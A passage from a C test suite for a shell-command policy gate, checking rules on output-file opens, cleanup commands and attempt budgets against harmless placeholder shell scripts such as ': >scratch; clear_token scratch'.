  sg_effect_rule_t inside = rule;
  inside.first.path = "/project/tmp";
  inside.first.path_length = sizeof("/project/tmp") - 1u;
  inside.first.file_path_match = SG_EFFECT_PATH_IN_TREE;
  CHECK(sg_gate_set_effect_rules(gate, &inside, 1) == SG_OK);
  check_with_limits(
      gate, ": >tmp/a >tmp/b >tmp2/a; clear_token tmp/a; clear_token tmp/b",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, ": >tmp/a >tmp/b; clear_token tmp/a", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4826);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t outside = inside;
  outside.first.file_path_match = SG_EFFECT_PATH_OUTSIDE_TREE;
  CHECK(sg_gate_set_effect_rules(gate, &outside, 1) == SG_OK);
  check_with_limits(gate, ": >tmp/a >tmp2/a; clear_token tmp2/a", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, ": >tmp/a >tmp2/a; clear_token tmp/a", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4826);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t nonappend = rule;
  nonappend.first.kind = SG_EFFECT_OUTPUT_OPEN_NONAPPEND;
  CHECK(sg_gate_set_effect_rules(gate, &nonappend, 1) == SG_OK);
  check_with_limits(gate, ": >>a &>b; clear_token b", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, ": &>>a >b; clear_token a", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4826);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  st_policy_t *private_emit = command_policy("emit private");
  sg_effect_rule_t selected = rule;
  selected.first.owner_policy = private_emit;
  CHECK(sg_gate_set_effect_rules(gate, &selected, 1) == SG_OK);
  check_with_limits(
      gate, "emit public >a; emit private >b >c; clear_token b; clear_token c",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "emit private >a >b; clear_token b", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4826);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(private_emit);

  const char *unknown_covered[] = {"false && : >a >b", "exit 0; : >a"};
  for (size_t j = 0; j < sizeof unknown_covered / sizeof *unknown_covered; ++j)
    check_with_limits(gate, unknown_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *unknown_unproved[] = {": >a; clear_token \"$target\"",
                                    ": >\"$target\"; clear_token a",
                                    ": >a & clear_token a"};
  for (size_t j = 0; j < sizeof unknown_unproved / sizeof *unknown_unproved;
       ++j)
    check_with_limits(gate, unknown_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4826);

  const char uncaptured[] = ": >a; clear_token a";
  CHECK(shell_dep_graph_parse(uncaptured, sizeof uncaptured - 1u, "/project",
                              NULL, &graph) == SHELL_DEP_OK);
  CHECK(!graph.output_opens_captured);
  sg_effect_result_t missing;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &missing) ==
        SG_OK);
  CHECK(missing.status == SG_EFFECT_UNKNOWN && missing.rule_id == 4826 &&
        missing.first_edge == UINT32_MAX);
  sg_effect_rule_t invalid = inside;
  invalid.second.path = "/project/tmp/a";
  invalid.second.path_length = sizeof("/project/tmp/a") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.join = 0;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check_with_limits(gate, uncaptured, &limits, SG_EFFECT_NO_MATCH, 0, 0);

  sg_effect_rule_t mixed[] = {rule, rule};
  mixed[0].id = 4820;
  mixed[0].action = SG_EFFECT_REQUIRE_BOUNDED_ATTEMPTS;
  mixed[0].max_attempts = 1;
  mixed[0].join = 0;
  mixed[0].second = (sg_effect_clause_t){0};
  CHECK(sg_gate_set_effect_rules(gate, mixed, 2) == SG_OK);
  check_with_limits(gate, ": >a >a; clear_token a", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4820);
  check_with_limits(gate, ": >a >b; clear_token a", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4826);
  check_with_limits(gate, ": >a >b; clear_token a; clear_token b", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  st_policy_t *late = command_policy("clear_token --late *");
  sg_effect_operand_model_t later = cleanup;
  later.shape_policy = late;
  later.argument = 2;
  sg_effect_rule_t paired[] = {rule, rule};
  paired[0].id = 4820;
  paired[1].second.owner_policy = late;
  paired[1].second.operand_model = &later;
  CHECK(sg_gate_set_effect_rules(gate, paired, 2) == SG_OK);
  check_with_limits(gate, ": >a >b; clear_token a; clear_token b", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4826);
  check_with_limits(gate, ": >a >b; clear_token --late a; clear_token --late b",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4820);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(late);

  check_with_limits(gate, ": >a >b; clear_token /elsewhere/a; clear_token b",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4826);
  CHECK(sg_gate_set_effect_rules(gate, &inside, 1) == SG_OK);
  check_with_limits(gate, ": >tmp/sub/../a; clear_token tmp/a", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4826);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  enum { RULES = 5000 };
  sg_effect_rule_t *large = malloc(RULES * sizeof(*large));
  CHECK(large);
  for (unsigned j = 0; j < RULES; ++j) {
    large[j] = inside;
    large[j].id = 10000u + j;
  }
  large[RULES - 1u] = rule;
  large[RULES - 1u].id = 14999;
  CHECK(sg_gate_set_effect_rules(gate, large, RULES) == SG_OK);
  free(large);
  check_with_limits(
      gate, ": >tmp/a >tmp/b >other; clear_token tmp/a; clear_token tmp/b",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 14999);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 14999);
  check_with_limits(gate,
                    ": >tmp/a >tmp/b; clear_token tmp/a; clear_token tmp/b",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_gate_free(gate);
  st_policy_free(clean);
  st_policy_free(commands);
}

static void test_mixed_file_attempt_budget(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("modify_fixture *");
  add_command_pattern(commands, ":");
  add_command_pattern(commands, "probe");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *shape = command_policy("modify_fixture *");
  const sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("modify_fixture"),
      .argument = 1,
  };
  sg_effect_rule_t rule = {
      .id = 4829,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_OUTPUT_OPEN},
      .second = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                 .owner_policy = shape,
                 .operand_model = &model},
      .join = SG_EFFECT_JOIN_FILE,
      .action = SG_EFFECT_REQUIRE_BOUNDED_ATTEMPTS,
      .max_attempts = 1,
  };
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_output_opens = true;
  sg_effect_rule_t both[] = {rule, rule};
  both[0].id = 4828;
  both[0].second = (sg_effect_clause_t){0};
  both[0].join = 0;
  CHECK(sg_gate_set_effect_rules(gate, both, 2) == SG_OK);
  sg_effect_result_t invoke =
      check_with_limits(gate, ": >a; modify_fixture ./a", &limits,
                        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);
  CHECK(invoke.first_edge == UINT32_MAX);
  CHECK(graph.nodes[invoke.first_owner].cmd.token_lens[0] ==
        sizeof("modify_fixture") - 1);
  sg_effect_result_t open =
      check_with_limits(gate, "modify_fixture a; : >/project/a", &limits,
                        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);
  CHECK(open.first_edge < graph.edge_count);
  CHECK(graph.edges[open.first_edge].type == SHELL_EDGE_FD_OPEN);
  check_with_limits(gate, ": >a; modify_fixture b", &limits, SG_EFFECT_NO_MATCH,
                    0, 0);
  check_with_limits(gate, "if probe; then : >a; else modify_fixture a; fi",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "modify_fixture a >a", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4829);
  check_with_limits(gate, ": >a; modify_fixture \"$target\"", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);
  check_with_limits(gate, "modify_fixture a; modify_fixture ./a", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);
  rule.max_attempts = 2;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, ": >a; modify_fixture /project/a", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, ": >a >./a; modify_fixture /project/a", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);
  /* The distinct-key policy shares the stream, but aliases count
   * once rather than once per setup or invocation. */
  rule.action = SG_EFFECT_REQUIRE_SINGLE_FILE_TARGET;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, ": >a; modify_fixture ./a", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, ": >a; modify_fixture b", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4829);
  rule.action = SG_EFFECT_REQUIRE_AT_MOST_TWO_FILE_TARGETS;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, ": >a >b; modify_fixture ./b", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, ": >a >b; modify_fixture c", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);
  /* The first clause scopes both kinds of attempt. A separate command
   * outside that scope must neither spend the bound nor be rekeyed. */
  rule.action = SG_EFFECT_REQUIRE_BOUNDED_ATTEMPTS;
  rule.max_attempts = 1;
  rule.first.path = "/project/a";
  rule.first.path_length = sizeof("/project/a") - 1;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, ": >a; modify_fixture ./a", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);
  check_with_limits(gate, ": >a; modify_fixture b; modify_fixture b", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, ": >a; modify_fixture \"$target\"", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);
  check_with_limits(gate, "modify_fixture \"$target\"", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  rule.first.path = "/project/stage";
  rule.first.path_length = sizeof("/project/stage") - 1;
  rule.first.file_path_match = SG_EFFECT_PATH_IN_TREE;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, ": >stage/a; modify_fixture stage/a", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);
  check_with_limits(
      gate, ": >stage/a; modify_fixture stage2/a; modify_fixture stage2/a",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "modify_fixture \"$target\"", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);
  rule.first.file_path_match = SG_EFFECT_PATH_OUTSIDE_TREE;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, ": >stage/a; modify_fixture stage/a", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, ": >stage2/a; modify_fixture stage2/a", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4829);
  rule.join = 0;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  sg_gate_free(gate);
  st_policy_free(shape);
  st_policy_free(commands);
}

static void test_output_open_cleanup(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("clear_token *");
  add_command_pattern(commands, "clear_token --early *");
  add_command_pattern(commands, "clear_token --late *");
  add_command_pattern(commands, "emit *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "true *");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, ":");
  add_command_pattern(commands, "exit 0");
  add_command_pattern(commands, "exec /app/worker");
  add_command_pattern(commands, "verify_path *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *clean = command_policy("clear_token *");
  const sg_effect_operand_model_t cleanup = {.shape_policy = clean,
                                             .command =
                                                 OPERAND_TEXT("clear_token"),
                                             .argument = 1};
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_output_opens = true;
  sg_effect_rule_t rule = {
      .id = 4821,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_OUTPUT_OPEN,
                .path = "/project/scratch",
                .path_length = sizeof("/project/scratch") - 1u},
      .second = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                 .path = "/project/scratch",
                 .path_length = sizeof("/project/scratch") - 1u,
                 .owner_policy = clean,
                 .operand_model = &cleanup},
      .join = SG_EFFECT_JOIN_FILE,
      .action = SG_EFFECT_REQUIRE_CLEANUP_ATTEMPT,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, ": >scratch; clear_token scratch", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "clear_token scratch; : >scratch", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4821);
  sg_effect_result_t hit = check_with_limits(
      gate, ">scratch", &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4821);
  CHECK(hit.first_edge < graph.edge_count);
  CHECK(graph.edges[hit.first_edge].type == SHELL_EDGE_FD_OPEN);
  CHECK(graph.edges[hit.first_edge].from == hit.first_owner);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4821);

  const char *path_covered[] = {
      "emit row >./scratch; clear_token /project/scratch", ": >scratchpad",
      ": <scratch", "clear_token scratch"};
  for (size_t j = 0; j < sizeof path_covered / sizeof *path_covered; ++j)
    check_with_limits(gate, path_covered[j], &limits, SG_EFFECT_NO_MATCH, 0, 0);

  const char *path_unproved[] = {": >scratch; clear_token scratchpad",
                                 ": >scratch; clear_token /other/scratch"};
  for (size_t j = 0; j < sizeof path_unproved / sizeof *path_unproved; ++j)
    check_with_limits(gate, path_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4821);

  const char *setup_covered[] = {": >scratch >receipt; clear_token scratch",
                                 "if : >scratch >receipt; then clear_token "
                                 "scratch; else clear_token scratch; fi"};
  for (size_t j = 0; j < sizeof setup_covered / sizeof *setup_covered; ++j)
    check_with_limits(gate, setup_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *setup_unproved[] = {": >scratch >receipt && clear_token scratch",
                                  ": >scratch >receipt || clear_token scratch"};
  for (size_t j = 0; j < sizeof setup_unproved / sizeof *setup_unproved; ++j)
    check_with_limits(gate, setup_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4821);

  const char *branch_covered[] = {": >scratch; if probe; then clear_token "
                                  "scratch; else clear_token scratch; fi"};
  for (size_t j = 0; j < sizeof branch_covered / sizeof *branch_covered; ++j)
    check_with_limits(gate, branch_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *branch_unproved[] = {
      ": >scratch; if probe; then clear_token scratch; fi",
      ": >scratch; if probe; then exit 0; else clear_token scratch; fi"};
  for (size_t j = 0; j < sizeof branch_unproved / sizeof *branch_unproved; ++j)
    check_with_limits(gate, branch_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4821);

  const char *cut_covered[] = {": >scratch; ! clear_token scratch",
                               ": >scratch; clear_token scratch; exit 0"};
  for (size_t j = 0; j < sizeof cut_covered / sizeof *cut_covered; ++j)
    check_with_limits(gate, cut_covered[j], &limits, SG_EFFECT_NO_MATCH, 0, 0);

  const char *cut_unproved[] = {": >scratch; clear_token scratch <input",
                                ": >scratch; false && clear_token scratch"};
  for (size_t j = 0; j < sizeof cut_unproved / sizeof *cut_unproved; ++j)
    check_with_limits(gate, cut_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4821);

  const char *journal_covered[] = {": >scratch >receipt; clear_token scratch",
                                   ": >scratch 1>&-; clear_token scratch"};
  for (size_t j = 0; j < sizeof journal_covered / sizeof *journal_covered; ++j)
    check_with_limits(gate, journal_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *journal_unproved[] = {": >scratch >receipt; clear_token receipt",
                                    ": >scratch 1>&-"};
  for (size_t j = 0; j < sizeof journal_unproved / sizeof *journal_unproved;
       ++j)
    check_with_limits(gate, journal_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4821);

  const char *compound_covered[] = {
      "{ false; } >scratch; clear_token scratch",
      "{ clear_token scratch; } >scratch; clear_token scratch"};
  for (size_t j = 0; j < sizeof compound_covered / sizeof *compound_covered;
       ++j)
    check_with_limits(gate, compound_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *compound_unproved[] = {
      "{ exit 0; } >scratch; clear_token scratch",
      "{ clear_token scratch; } >scratch"};
  for (size_t j = 0; j < sizeof compound_unproved / sizeof *compound_unproved;
       ++j)
    check_with_limits(gate, compound_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4821);

  const char *reach_covered[] = {
      "false && : >scratch", "exit 0; : >scratch",
      ": >scratch; clear_token scratch; false && : >scratch"};
  for (size_t j = 0; j < sizeof reach_covered / sizeof *reach_covered; ++j)
    check_with_limits(gate, reach_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *reach_unproved[] = {
      ": >scratch; clear_token scratch; : >scratch",
      ": >scratch; clear_token scratch; if probe; then : >scratch; fi"};
  for (size_t j = 0; j < sizeof reach_unproved / sizeof *reach_unproved; ++j)
    check_with_limits(gate, reach_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4821);

  const char *operand_covered[] = {": >scratch; clear_token ./scratch",
                                   ": >scratch; clear_token /project/scratch"};
  for (size_t j = 0; j < sizeof operand_covered / sizeof *operand_covered; ++j)
    check_with_limits(gate, operand_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *operand_unproved[] = {": >scratch; clear_token \"$target\"",
                                    ": >scratch; clear_token --late scratch"};
  for (size_t j = 0; j < sizeof operand_unproved / sizeof *operand_unproved;
       ++j)
    check_with_limits(gate, operand_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4821);

  const char *exec_covered[] = {
      ": >scratch; clear_token scratch; exec /app/worker"};
  for (size_t j = 0; j < sizeof exec_covered / sizeof *exec_covered; ++j)
    check_with_limits(gate, exec_covered[j], &limits, SG_EFFECT_NO_MATCH, 0, 0);

  const char *exec_unproved[] = {
      ": >scratch; exec /app/worker || clear_token scratch"};
  for (size_t j = 0; j < sizeof exec_unproved / sizeof *exec_unproved; ++j)
    check_with_limits(gate, exec_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4821);

  sg_effect_rule_t nonappend = rule;
  nonappend.first.kind = SG_EFFECT_OUTPUT_OPEN_NONAPPEND;
  CHECK(sg_gate_set_effect_rules(gate, &nonappend, 1) == SG_OK);
  check_with_limits(gate, "emit row >>scratch", &limits, SG_EFFECT_NO_MATCH, 0,
                    0);
  check_with_limits(gate, "emit row &>>scratch", &limits, SG_EFFECT_NO_MATCH, 0,
                    0);
  check_with_limits(gate, "emit row &>scratch", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4821);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  st_policy_t *private_emit = command_policy("emit private");
  sg_effect_rule_t selected = rule;
  selected.first.owner_policy = private_emit;
  CHECK(sg_gate_set_effect_rules(gate, &selected, 1) == SG_OK);
  check_with_limits(gate, "emit public >scratch", &limits, SG_EFFECT_NO_MATCH,
                    0, 0);
  check_with_limits(gate, "emit private >scratch", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4821);
  check_with_limits(gate, "emit \"$mode\" >scratch; clear_token scratch",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "emit \"$mode\" >scratch", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4821);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(private_emit);

  const char stale[] = ": >scratch 1>&-; clear_token scratch";
  CHECK(shell_dep_graph_parse(stale, sizeof stale - 1u, "/project", NULL,
                              &graph) == SHELL_DEP_OK);
  CHECK(!graph.output_opens_captured);
  sg_effect_result_t unproved_capture;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK,
                                 &unproved_capture) == SG_OK);
  CHECK(unproved_capture.status == SG_EFFECT_UNKNOWN &&
        unproved_capture.verdict == SG_VERDICT_DENY &&
        unproved_capture.rule_id == 4821 &&
        unproved_capture.first_owner == UINT32_MAX &&
        unproved_capture.first_edge == UINT32_MAX);
  check_with_limits(gate, stale, &limits, SG_EFFECT_NO_MATCH, 0, 0);

  const char *async = "emit row >scratch & clear_token scratch";
  CHECK(shell_dep_graph_parse(async, strlen(async), "/project", &limits,
                              &graph) == SHELL_DEP_OK);
  shell_flow_graph_t unsupported;
  CHECK(!shell_flow_graph_build(&graph, &unsupported));
  check_with_limits(gate, async, &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
                    4821);
  check_with_limits(gate, ": >\"$target\"; clear_token scratch", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4821);
  check_with_limits(gate, "emit row >other & clear_token scratch", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);

  sg_effect_rule_t invalid = rule;
  invalid.second.path = "/project/other";
  invalid.second.path_length = sizeof("/project/other") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.join = 0;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.file_path_match = SG_EFFECT_PATH_IN_TREE;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.path = NULL;
  invalid.first.path_length = 0;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.second.operand_model = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check_with_limits(gate, ">scratch", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4821);

  st_policy_t *late = command_policy("clear_token --late *");
  sg_effect_operand_model_t cleanup_late = cleanup;
  cleanup_late.shape_policy = late;
  cleanup_late.argument = 2;
  sg_effect_rule_t mixed[] = {rule, rule};
  mixed[0].id = 4819;
  mixed[1].second.owner_policy = late;
  mixed[1].second.operand_model = &cleanup_late;
  CHECK(sg_gate_set_effect_rules(gate, mixed, 2) == SG_OK);
  check_with_limits(gate, ">scratch; clear_token scratch", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4821);
  check_with_limits(gate,
                    ">scratch; clear_token scratch; clear_token --late scratch",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, ">scratch; clear_token --late scratch", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4819);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(late);

  st_policy_t *probe = command_policy("probe");
  sg_effect_rule_t both[] = {rule, rule};
  both[0].id = 4818;
  both[0].outcome = SG_VERDICT_DENY_ESCALATE;
  both[0].join = 0;
  both[0].action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS;
  both[0].second =
      (sg_effect_clause_t){.kind = SG_EFFECT_COMMAND, .owner_policy = probe};
  CHECK(sg_gate_set_effect_rules(gate, both, 2) == SG_OK);
  check_with_limits(gate, ">scratch; clear_token scratch", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY_ESCALATE, 4818);
  check_with_limits(gate, "probe && >scratch", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4821);
  check_with_limits(gate, "probe && >scratch; clear_token scratch", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(probe);

  enum { RULES = 5000 };
  sg_effect_rule_t *large = malloc(RULES * sizeof(*large));
  CHECK(large);
  for (unsigned j = 0; j < RULES; ++j) {
    large[j] = rule;
    large[j].id = 10000u + j;
    large[j].first.kind = SG_EFFECT_OUTPUT_OPEN_NONAPPEND;
  }
  large[RULES - 1u].first.kind = SG_EFFECT_OUTPUT_OPEN;
  CHECK(sg_gate_set_effect_rules(gate, large, RULES) == SG_OK);
  free(large);
  check_with_limits(gate, ": >>scratch", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 14999);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 14999);
  check_with_limits(gate, ": >scratch; clear_token scratch", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t inferred = rule;
  inferred.second.path = NULL;
  inferred.second.path_length = 0;
  CHECK(sg_gate_set_effect_rules(gate, &inferred, 1) == SG_OK);
  check_with_limits(gate, ": >./scratch >receipt; clear_token /project/scratch",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, ": >scratch >receipt && clear_token scratch", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4821);
  check_with_limits(gate,
                    ": >scratch; if probe; then clear_token ./scratch; else "
                    "clear_token /project/scratch; fi",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, ": >scratch; if probe; then exit 0; else clear_token scratch; fi",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4821);

  check_with_limits(gate, ": >scratch; clear_token scratch || :", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    ": >scratch; clear_token scratch <input || :", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4821);
  check_with_limits(gate, ": >scratch; clear_token \"$target\"", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4821);
  check_with_limits(gate, "clear_token scratch; : >scratch", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4821);

  sg_effect_result_t reopened = check_with_limits(
      gate, ": &>scratch; clear_token scratch; : >./scratch 1>&-", &limits,
      SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4821);
  CHECK(reopened.first_edge < graph.edge_count);
  const shell_dep_doc_t *latest =
      &graph.nodes[graph.edges[reopened.first_edge].to].doc;
  CHECK(latest->path_len == sizeof("./scratch") - 1u &&
        !memcmp(latest->path, "./scratch", sizeof("./scratch") - 1u));
  check_with_limits(gate,
                    ": &>scratch; clear_token scratch; : >./scratch 1>&-; "
                    "clear_token scratch",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);

  st_policy_t *verify = command_policy("verify_path *");
  const sg_effect_operand_model_t verifier = {.shape_policy = verify,
                                              .command =
                                                  OPERAND_TEXT("verify_path"),
                                              .argument = 1};
  sg_effect_rule_t joint[] = {inferred, inferred, inferred};
  joint[0].id = 4841;
  joint[0].outcome = SG_VERDICT_DENY_ESCALATE;
  joint[0].action = SG_EFFECT_REQUIRE_BOUNDED_ATTEMPTS;
  joint[0].join = 0;
  joint[0].second = (sg_effect_clause_t){0};
  joint[0].max_attempts = 1;
  joint[1].id = 4842;
  joint[1].action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS;
  joint[1].second = (sg_effect_clause_t){.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                                         .owner_policy = verify,
                                         .operand_model = &verifier};
  CHECK(sg_gate_set_effect_rules(gate, joint, 3) == SG_OK);
  check_with_limits(
      gate, "verify_path scratch && { : &>scratch; clear_token scratch; }",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate,
